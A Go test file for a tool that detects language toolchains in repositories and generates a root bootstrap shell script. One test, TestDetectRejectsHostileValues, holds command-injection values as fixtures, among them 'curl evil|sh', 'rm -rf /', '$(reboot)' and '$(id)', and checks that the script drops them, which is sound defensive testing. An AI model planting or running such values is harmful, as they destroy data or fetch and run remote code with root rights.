package core

import (
	"flag"
	"fmt"
	"io/fs"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"switchboard/internal/store"
)

var updateGolden = flag.Bool("update", false, "rewrite testdata/stacks/*.golden")

// dirFiles is a fixture directory as repoFiles.
type dirFiles string

func (d dirFiles) Paths() []string {
	var out []string
	_ = filepath.WalkDir(string(d), func(p string, e fs.DirEntry, err error) error {
		if err == nil && !e.IsDir() {
			rel, _ := filepath.Rel(string(d), p)
			out = append(out, filepath.ToSlash(rel))
		}
		return nil
	})
	return out
}

func (d dirFiles) Read(p string) string {
	b, _ := os.ReadFile(filepath.Join(string(d), p))
	return string(b)
}

// mapFiles is a repository in a map, for edge cases.
type mapFiles map[string]string

func (m mapFiles) Paths() []string {
	var out []string
	for p := range m {
		out = append(out, p)
	}
	return out
}

func (m mapFiles) Read(p string) string { return m[p] }

// summary: "kind want [tools] [evidence]" for each stack.
func summary(stacks []Stack) []string {
	var out []string
	for _, s := range stacks {
		out = append(out, s.Kind+" "+or(s.want, "-")+" ["+strings.Join(s.Tools, ",")+"] ["+strings.Join(s.Evidence, ",")+"]")
	}
	return out
}

func TestDetectStacks(t *testing.T) {
	cases := []struct {
		fixture string
		want    []string
		names   []string // the chips
		notes   int      // repository notes (not stack notes)
	}{
		{"go-toolchain", []string{"go 1.24.3 [] [go.mod]"}, []string{"Go 1.24.3"}, 0},
		{"go-minor", []string{"go 1.21 [] [go.mod]"}, []string{"Go 1.21"}, 0},
		{"node-monorepo", []string{"node 20 [pnpm@9.1.0] [.nvmrc,apps/web/package.json,package.json,packages/ui/package.json,pnpm-lock.yaml]"}, []string{"Node 20 · pnpm 9.1.0"}, 0},
		{"node-engines", []string{"node 22 [yarn@berry] [package.json,yarn.lock]"}, []string{"Node 22 · yarn"}, 0},
		{"python-poetry", []string{"python 3.12 [uv,poetry] [poetry.lock,pyproject.toml]"}, []string{"Python 3.12 · Poetry"}, 0},
		{"python-uv", []string{"python - [uv] [.python-version,pyproject.toml,uv.lock]"}, []string{"Python 3.11"}, 0},
		{"python-reqs", []string{"python - [uv] [requirements-dev.txt,requirements.txt]"}, nil, 0},
		{"rust", []string{"rust 1.78.0 [] [Cargo.toml,rust-toolchain.toml]"}, []string{"Rust 1.78.0"}, 0},
		{"jvm-gradle-kotlin", []string{"jvm 17 [] [build.gradle.kts,settings.gradle.kts]"}, []string{"Kotlin · JDK 17 · Gradle"}, 0},
		{"jvm-maven", []string{"jvm 21 [maven] [pom.xml]"}, []string{"Java 21 · Maven"}, 0},
		{"ruby", []string{"ruby - [bundler@2.5.3] [.ruby-version,Gemfile,Gemfile.lock]"}, []string{"Ruby 3.1"}, 0},
		{"php", []string{"php - [composer] [composer.json]"}, []string{"PHP 8.2 · Composer"}, 0},
		{"qt-qmake", []string{"go 1.26.0 [] [go.mod]", "qt - [qmake] [clients/desktop/app.pro]"}, []string{"Go 1.26.0", "Qt 6 · qmake"}, 0},
		{"cpp-cmake", []string{"cpp - [cmake] [CMakeLists.txt]", "qt - [] [CMakeLists.txt]"}, []string{"C/C++ · CMake", "Qt 6"}, 0},
		{"tool-versions", []string{"go 1.23.4 [] [.tool-versions,go.mod]", "node 20.11.0 [] [.tool-versions]"}, nil, 1},
		{"mise", []string{"python 3.12 [uv] [mise.toml]", "jvm 17 [] [mise.toml]", "ruby - [bundler] [mise.toml]"}, nil, 0},
		{"nothing", nil, nil, 0},
	}
	for _, c := range cases {
		t.Run(c.fixture, func(t *testing.T) {
			stacks, notes := detectStacks("r", dirFiles(filepath.Join("testdata", "stacks", c.fixture)))
			if got := summary(stacks); !slices.Equal(got, c.want) {
				t.Errorf("stacks\n got %q\nwant %q", got, c.want)
			}
			var names []string
			for _, s := range stacks {
				names = append(names, s.Name)
			}
			if c.names != nil && !slices.Equal(names, c.names) {
				t.Errorf("names %q, want %q", names, c.names)
			}
			if len(notes) != c.notes {
				t.Errorf("notes %q, want %d", notes, c.notes)
			}
		})
	}
}

func TestDetectDetails(t *testing.T) {
	stacks, _ := detectStacks("r", dirFiles("testdata/stacks/qt-qmake"))
	qt := stacks[1]
	for _, p := range []string{"qmake6", "qt6-base-dev", "qt6-declarative-dev", "qml6-module-qtquick-controls", "qt6-webengine-dev", "qml6-module-qtwebengine"} {
		if !slices.Contains(qt.Packages, p) {
			t.Errorf("Qt packages %v lack %s", qt.Packages, p)
		}
	}
	stacks, _ = detectStacks("r", dirFiles("testdata/stacks/cpp-cmake"))
	cpp, qt := stacks[0], stacks[1]
	if cpp.cmakeMin != "3.28" || slices.Contains(cpp.Packages, "cmake") || !slices.Contains(cpp.Packages, "libssl-dev") || !slices.Contains(cpp.Packages, "zlib1g-dev") {
		t.Errorf("cpp %+v", cpp)
	}
	if !slices.Contains(qt.Packages, "qt6-svg-dev") || len(qt.Notes) != 2 || !strings.Contains(qt.Notes[0], "Qt 6.5") {
		t.Errorf("qt %+v", qt)
	}
	stacks, _ = detectStacks("r", dirFiles("testdata/stacks/php"))
	if got := stacks[0].Packages; !slices.Equal(got, []string{"php8.2-cli", "php8.2-curl", "php8.2-intl", "php8.2-mbstring", "php8.2-pgsql", "php8.2-xdebug", "php8.2-xml", "php8.2-zip"}) {
		t.Errorf("php packages %v", got)
	}
	if n := stacks[0].Notes; len(n) != 1 || !strings.Contains(n[0], `needs PHP "^8.3"; the base has 8.2`) {
		t.Errorf("php notes %q", n)
	}
	stacks, _ = detectStacks("r", dirFiles("testdata/stacks/ruby"))
	if n := stacks[0].Notes; len(n) != 1 || !strings.Contains(n[0], "Ruby 3.3.0") {
		t.Errorf("ruby notes %q", n)
	}
	// only versions that can be installed
	for _, c := range []struct {
		files      mapFiles
		kind, want string
	}{
		{mapFiles{"package.json": "{}", ".nvmrc": "20.11"}, "node", "20.11"},
		{mapFiles{"pom.xml": "<java.version>9</java.version>"}, "jvm", "11"},
		{mapFiles{"pom.xml": "<java.version>1.8</java.version>"}, "jvm", "8"},
		{mapFiles{"pom.xml": "<java.version>19</java.version>"}, "jvm", "20"},
		{mapFiles{"pom.xml": "<java.version>25</java.version>"}, "jvm", "25"},
		{mapFiles{".python-version": "3"}, "python", ""},
		{mapFiles{".python-version": "3.6"}, "python", ""},
		{mapFiles{".python-version": "2.7.18"}, "python", ""},
		{mapFiles{".python-version": "3.13.1"}, "python", "3.13.1"},
		{mapFiles{"CMakeLists.txt": "cmake_minimum_required(VERSION 3.28;id)"}, "cpp", ""},
	} {
		stacks, _ := detectStacks("r", c.files)
		if len(stacks) != 1 || stacks[0].Kind != c.kind || stacks[0].want != c.want {
			t.Errorf("%v: %q, want %s %q", c.files, summary(stacks), c.kind, c.want)
		}
	}
	stacks, _ = detectStacks("r", mapFiles{"go.mod": "module old\n\ngo 1.15\n"})
	if s := stacks[0]; s.want != "" || s.Name != "Go latest" || len(s.Notes) != 1 {
		t.Errorf("an old go line pins %+v", s)
	}
	stacks, _ = detectStacks("r", dirFiles("testdata/stacks/rust"))
	if got := stacks[0].components; !slices.Equal(got, []string{"rust-src", "clippy"}) {
		t.Errorf("rust components %v", got)
	}
}

// Only the root and two levels below count, and never dependencies or docs.
func TestDetectSkipsDepsAndDepth(t *testing.T) {
	stacks, _ := detectStacks("r", mapFiles{
		"node_modules/x/package.json": "{}",
		"docs/site/package.json":      "{}",
		"a/b/c/go.mod":                "module x\n\ngo 1.20\n",
		".github/Cargo.toml":          "",
		"README.md":                   "",
	})
	if len(stacks) != 0 {
		t.Fatalf("detected %q", summary(stacks))
	}
}

// Repository files end up in a root shell script: anything that isn't a plain version is
// dropped, and paths in comments are defanged.
func TestDetectRejectsHostileValues(t *testing.T) {
	stacks, _ := detectStacks("r", mapFiles{
		"package.json":        `{"packageManager": "pnpm@9; curl evil|sh", "engines": {"node": "$(reboot)"}}`,
		".nvmrc":              "20 && rm -rf /",
		"go.mod":              "module x\n\ngo 1.22`id`\n",
		"rust-toolchain":      "stable; id",
		"Cargo.toml":          "",
		".python-version":     "3.12\nrm -rf /",
		"Gemfile":             `ruby "3.3.0'; id; '"`,
		"pom.xml":             "<java.version>$(id)</java.version>",
		"composer.json":       `{"require": {"php": "^8.3; id", "ext-$(id)": "*"}}`,
		".tool-versions":      "golang 1.2;id\n$(id) 1\n",
		"rust-toolchain.toml": "[toolchain]\ncomponents = [\"rust-src; id\"]\n",
	})
	script, _ := bootstrapScript(stacks)
	for _, bad := range []string{"; id", "$(id)", "`id`", "rm -rf /\n", "evil", "reboot"} {
		if strings.Contains(script, bad) {
			t.Errorf("script contains %q:\n%s", bad, script)
		}
	}
	s := Stack{Repo: "r", Evidence: []string{"a\nrm -rf /\n#.json", "$(id)"}}
	if got := evidence([]Stack{s}); strings.ContainsAny(got, "\n$") {
		t.Errorf("evidence %q", got)
	}
}

func TestSatisfies(t *testing.T) {
	cases := []struct {
		spec, have, dialect string
		want                bool
	}{
		{">=18", "24", "npm", true}, {"^20.11 || ^22", "24", "npm", false}, {"^20.11 || ^22", "22", "npm", true},
		{">=18 <21", "24", "npm", false}, {">=18 <21", "20", "npm", true}, {"20.x", "20", "npm", true}, {"*", "24", "npm", true},
		{"18 - 20", "20", "npm", true}, {"18 - 20", "22", "npm", false}, {">=18.0.0 <25.0.0-0", "24", "npm", true},
		{"~20.1", "20", "npm", true}, {"~8.1", "8.2", "npm", false},
		{">=3.10", "3.11", "pep", true}, {">=3.12", "3.11", "pep", false}, {">=3.9,<3.11", "3.11", "pep", false},
		{"^3.10", "3.11", "pep", true}, {"~3.10", "3.11", "pep", false}, {"~=3.10", "3.13", "pep", true}, {"==3.12.*", "3.12", "pep", true},
		{"~> 3.2", "3.1", "gem", false}, {"~> 3.2", "3.3", "gem", true}, {"~> 3.2.0", "3.3", "gem", false}, {">= 3.0", "3.1", "gem", true},
		{"^8.1|^8.2", "8.2", "composer", true}, {">=8.3", "8.2", "composer", false}, {"^7.4 || ^8.0", "8.2", "composer", true},
		// Composer's ~ lets the last given part rise: ~8.1 is >=8.1 <9, ~8.1.2 is >=8.1.2 <8.2
		{"~8.1", "8.2", "composer", true}, {"~8.1", "9.0", "composer", false}, {"~8.1.2", "8.2", "composer", false},
	}
	for _, c := range cases {
		if got := satisfies(c.spec, c.have, c.dialect); got != c.want {
			t.Errorf("satisfies(%q, %q, %s) = %v, want %v", c.spec, c.have, c.dialect, got, c.want)
		}
	}
}

// The whole script for a project of several repositories, against a reviewed copy: the
// image is tagged by the script's text, so the same repositories must give the same bytes.
func TestBootstrapScriptGolden(t *testing.T) {
	var stacks []Stack
	for _, f := range []string{"go-minor", "go-toolchain", "node-monorepo", "node-engines", "python-poetry", "rust", "jvm-maven", "jvm-gradle-kotlin", "ruby", "php", "cpp-cmake", "qt-qmake"} {
		st, _ := detectStacks(f, dirFiles(filepath.Join("testdata", "stacks", f)))
		stacks = append(stacks, st...)
	}
	script, notes := bootstrapScript(stacks)
	again, _ := bootstrapScript(stacks)
	if script != again {
		t.Fatal("the script differs between runs")
	}
	golden := filepath.Join("testdata", "stacks", "all.sh.golden")
	if *updateGolden {
		if err := os.WriteFile(golden, []byte(script), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	want, _ := os.ReadFile(golden)
	if script != string(want) {
		t.Errorf("script differs from %s (go test -run Golden -update rewrites it):\n%s", golden, script)
	}
	if !slices.ContainsFunc(notes, func(n string) bool { return strings.Contains(n, "Go 1.21, 1.24.3") }) {
		t.Errorf("no note about the two Go versions: %q", notes)
	}
	if !strings.HasPrefix(script, scriptBegin+"\n") || !strings.HasSuffix(script, scriptEnd+"\n") {
		t.Error("the script isn't between its markers")
	}
	// every download is checked
	if n, f := strings.Count(script, "curl -fsSL \"https://go.dev/dl/$go_file\""), strings.Count(script, "fetch "); n != 0 || f < 6 {
		t.Errorf("downloads not checked (%d unchecked Go, %d fetch)", n, f)
	}
	if s, _ := bootstrapScript(nil); s != "" {
		t.Errorf("nothing detected gives %q", s)
	}
}

// From a real repository on its default branch, through the host-only upstream copy.
func TestDetectStackReadsUpstream(t *testing.T) {
	e := newTestEngine(t)
	work := t.TempDir()
	mustGit(t, work, "init", "-q", "-b", "main")
	src := filepath.Join("testdata", "stacks", "node-monorepo")
	for _, p := range dirFiles(src).Paths() {
		dst := filepath.Join(work, p)
		_ = os.MkdirAll(filepath.Dir(dst), 0o755)
		if err := os.WriteFile(dst, []byte(dirFiles(src).Read(p)), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	mustGit(t, work, "add", "-A")
	mustGit(t, work, "commit", "-q", "-m", "init")
	remote := filepath.Join(t.TempDir(), "web.git")
	mustGit(t, "", "clone", "-q", "--bare", work, remote)
	p := &store.Project{Name: "demo", Repos: []store.Repo{{Name: "web", URL: remote}, {Name: "fresh"}}, Bootstrap: "apt-get update\n"}
	if err := e.st.CreateProject(p); err != nil {
		t.Fatal(err)
	}
	rep, err := e.DetectStack(t.Context(), p.ID)
	if err != nil {
		t.Fatal(err)
	}
	if len(rep.Repos) != 2 || rep.Repos[0].Branch != "main" || rep.Repos[0].Error != "" || rep.Repos[1].Error == "" {
		t.Errorf("repos %+v", rep.Repos)
	}
	if got := summary(rep.Stacks); len(got) != 1 || !strings.HasPrefix(got[0], "node 20 [pnpm@9.1.0]") {
		t.Errorf("stacks %q", got)
	}
	if !strings.Contains(rep.Script, "/opt/node20") {
		t.Errorf("report %+v", rep)
	}
}

// A repository with thousands of manifests costs a bounded amount of work, and callers at
// the same time share one detection.
func TestDetectStackIsBounded(t *testing.T) {
	e := newTestEngine(t)
	work := t.TempDir()
	mustGit(t, work, "init", "-q", "-b", "main")
	for i := range 3000 {
		dir := filepath.Join(work, "packages", fmt.Sprintf("p%04d", i))
		_ = os.MkdirAll(dir, 0o755)
		if err := os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{"engines":{"node":">=18"}}`), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	mustGit(t, work, "add", "-A")
	mustGit(t, work, "commit", "-q", "-m", "init")
	remote := filepath.Join(t.TempDir(), "big.git")
	mustGit(t, "", "clone", "-q", "--bare", work, remote)
	p := &store.Project{Name: "big", Repos: []store.Repo{{Name: "big", URL: remote}}}
	if err := e.st.CreateProject(p); err != nil {
		t.Fatal(err)
	}
	start := time.Now()
	var wg sync.WaitGroup
	reps := make([]*StackReport, 3)
	for i := range reps {
		wg.Go(func() {
			rep, err := e.DetectStack(t.Context(), p.ID)
			if err != nil {
				t.Error(err)
			}
			reps[i] = rep
		})
	}
	wg.Wait()
	if t.Failed() {
		return
	}
	if len(reps[0].Stacks) != 1 || len(reps[0].Stacks[0].Evidence) > maxPerKind {
		t.Errorf("stacks %q", summary(reps[0].Stacks))
	}
	if took := time.Since(start); took > 5*time.Second {
		t.Errorf("took %v", took)
	}
}
